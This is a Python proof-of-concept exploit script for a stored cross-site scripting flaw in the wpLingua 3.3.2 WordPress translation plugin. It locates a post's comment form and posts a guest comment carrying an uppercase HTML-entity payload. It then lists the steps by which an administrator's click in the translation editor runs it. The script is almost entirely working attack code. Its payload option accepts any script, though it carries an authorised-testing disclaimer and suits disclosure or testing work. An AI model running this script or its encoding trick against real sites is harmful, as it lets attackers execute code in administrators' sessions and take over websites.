#!/usr/bin/env python3
"""
wpLingua 3.3.2 - Stored XSS in the translation editor (attacker side).

This script submits a guest comment containing an uppercase HTML-entity XSS
payload to a WordPress post/page that is translated by wpLingua. When an
administrator opens the wpLingua translation editor and clicks the malicious
translation, the payload is decoded client-side and executed in the admin
session.

Usage:
    python3 poc.py --url=http://target/post-or-page/

Only use this script against systems you are authorized to test.
"""

from __future__ import annotations

import argparse
import random
import ssl
import string
import sys
from html.parser import HTMLParser
from http.cookiejar import CookieJar
from urllib.error import HTTPError, URLError
from urllib.parse import urlencode, urljoin
from urllib.request import (
    HTTPCookieProcessor,
    HTTPSHandler,
    Request,
    build_opener as urllib_build_opener,
)

DEFAULT_PAYLOAD = (
    "Great product &LT;details open ontoggle=alert(document.domain)&GT; buy now"
)

USER_AGENT = (
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 "
    "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
)


class CommentFormParser(HTMLParser):
    """Extract the WordPress comment form action, post ID and language links."""

    def __init__(self) -> None:
        super().__init__(convert_charrefs=False)
        self.action: str | None = None
        self.post_id: str | None = None
        self.html_lang: str | None = None
        self.hreflangs: list[tuple[str, str]] = []

    def handle_starttag(self, tag: str, attrs: list[tuple[str, str | None]]) -> None:
        values = {key: (value or "") for key, value in attrs}

        if tag == "html" and values.get("lang"):
            self.html_lang = values["lang"]

        elif tag == "form":
            action = values.get("action", "")
            if "wp-comments-post.php" in action:
                self.action = action

        elif tag == "input":
            if values.get("name") == "comment_post_ID" and values.get("value"):
                self.post_id = values["value"]

        elif tag == "link":
            rel = values.get("rel", "").lower().split()
            if (
                "alternate" in rel
                and values.get("hreflang")
                and values.get("href")
            ):
                self.hreflangs.append(
                    (values["hreflang"], values["href"])
                )


def make_opener(insecure: bool):
    context = ssl.create_default_context()
    if insecure:
        context.check_hostname = False
        context.verify_mode = ssl.CERT_NONE

    return urllib_build_opener(
        HTTPCookieProcessor(CookieJar()),
        HTTPSHandler(context=context),
    )


def http_request(
    opener,
    url: str,
    data: dict[str, str] | None = None,
    referer: str | None = None,
    timeout: int = 15,
):
    headers = {
        "User-Agent": USER_AGENT,
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
        "Accept-Language": "en-US,en;q=0.9",
    }
    if referer:
        headers["Referer"] = referer

    body = None
    if data is not None:
        body = urlencode(data).encode("utf-8")
        headers["Content-Type"] = "application/x-www-form-urlencoded"

    request = Request(url, data=body, headers=headers)

    try:
        with opener.open(request, timeout=timeout) as response:
            charset = response.headers.get_content_charset() or "utf-8"
            text = response.read().decode(charset, errors="replace")
            return response.geturl(), response.status, text, response.headers
    except HTTPError as error:
        charset = error.headers.get_content_charset() or "utf-8"
        text = error.read().decode(charset, errors="replace")
        return error.geturl(), error.code, text, error.headers


def random_email() -> str:
    token = "".join(
        random.choice(string.ascii_lowercase + string.digits)
        for _ in range(10)
    )
    return f"wplng.{token}@example.com"


def find_trigger_url(parser: CommentFormParser, page_url: str) -> str | None:
    for language, href in parser.hreflangs:
        if language in ("x-default", parser.html_lang):
            continue
        candidate = urljoin(page_url, href)
        if candidate.rstrip("/") != page_url.rstrip("/"):
            return candidate
    return None


def main() -> int:
    argument_parser = argparse.ArgumentParser(
        description=(
            "Submit the wpLingua 3.3.2 stored-XSS payload as a guest comment "
            "to a WordPress post/page."
        )
    )
    argument_parser.add_argument(
        "--url",
        required=True,
        help="URL of a WordPress post/page with comments enabled.",
    )
    argument_parser.add_argument(
        "--payload",
        default=DEFAULT_PAYLOAD,
        help="Comment body to submit (default: built-in XSS payload).",
    )
    argument_parser.add_argument(
        "--name",
        default="wpLingua Guest",
        help="Comment author name.",
    )
    argument_parser.add_argument(
        "--email",
        default=None,
        help="Comment author email (default: random address).",
    )
    argument_parser.add_argument(
        "--timeout",
        type=int,
        default=15,
        help="HTTP timeout in seconds (default: 15).",
    )
    argument_parser.add_argument(
        "--insecure",
        action="store_true",
        help="Disable TLS certificate verification.",
    )
    args = argument_parser.parse_args()

    opener = make_opener(args.insecure)
    email = args.email or random_email()

    print(f"[*] Target       : {args.url}")
    print(f"[*] Author       : {args.name} <{email}>")
    print(f"[*] Payload      : {args.payload}")

    try:
        final_url, status, page_html, _ = http_request(
            opener,
            args.url,
            timeout=args.timeout,
        )
    except (URLError, OSError) as error:
        print(f"[-] Could not fetch target: {error}", file=sys.stderr)
        return 1

    print(f"[*] Page status  : HTTP {status} ({final_url})")

    page_parser = CommentFormParser()
    page_parser.feed(page_html)

    if not page_parser.post_id:
        print(
            "[-] Could not find comment_post_ID. Is this a single post/page "
            "with comments enabled?",
            file=sys.stderr,
        )
        return 1

    action_url = urljoin(
        final_url,
        page_parser.action or "/wp-comments-post.php",
    )

    print(f"[*] Post ID      : {page_parser.post_id}")
    print(f"[*] Comment URL  : {action_url}")

    comment_data = {
        "comment_post_ID": page_parser.post_id,
        "comment_parent": "0",
        "author": args.name,
        "email": email,
        "url": "",
        "comment": args.payload,
        "submit": "Post Comment",
    }

    try:
        result_url, result_status, result_html, _ = http_request(
            opener,
            action_url,
            data=comment_data,
            referer=final_url,
            timeout=args.timeout,
        )
    except (URLError, OSError) as error:
        print(f"[-] Could not submit comment: {error}", file=sys.stderr)
        return 1

    lowered = result_html.lower()
    moderated = (
        "unapproved=" in result_url
        or "moderation-hash" in result_url
        or "awaiting moderation" in lowered
    )
    duplicate = "duplicate comment" in lowered

    print(f"[+] Submit status: HTTP {result_status}")
    print(f"[+] Result URL   : {result_url}")

    if duplicate:
        print("[-] WordPress rejected the comment as a duplicate.")
        print("    Try again with a different --email or --payload.")
        return 1

    if moderated:
        print("[!] Comment accepted but is pending moderation.")
        print("    An administrator must approve it before it is rendered.")
    else:
        print("[+] Comment submitted/approved.")

    trigger_url = find_trigger_url(page_parser, final_url)
    if trigger_url:
        trigger_editor = trigger_url.rstrip("/") + "/?wplng-mode=editor"
        trigger_list = trigger_url.rstrip("/") + "/?wplng-mode=list"
    else:
        trigger_editor = args.url.rstrip("/") + "/?wplng-mode=editor"
        trigger_list = args.url.rstrip("/") + "/?wplng-mode=list"

    print()
    print("[>] Attacker step is complete.")
    print("[>] Administrator/victim steps:")
    print("    1. Log in to wp-admin and approve the pending comment.")
    print("    2. Open the translated page so wpLingua translates the comment.")
    print(f"    3. Open: {trigger_editor}")
    print(f"       or  : {trigger_list}")
    print("    4. Click the translation that contains the payload text.")
    print("    5. The browser executes alert(document.domain).")

    return 0


if __name__ == "__main__":
    raise SystemExit(main())
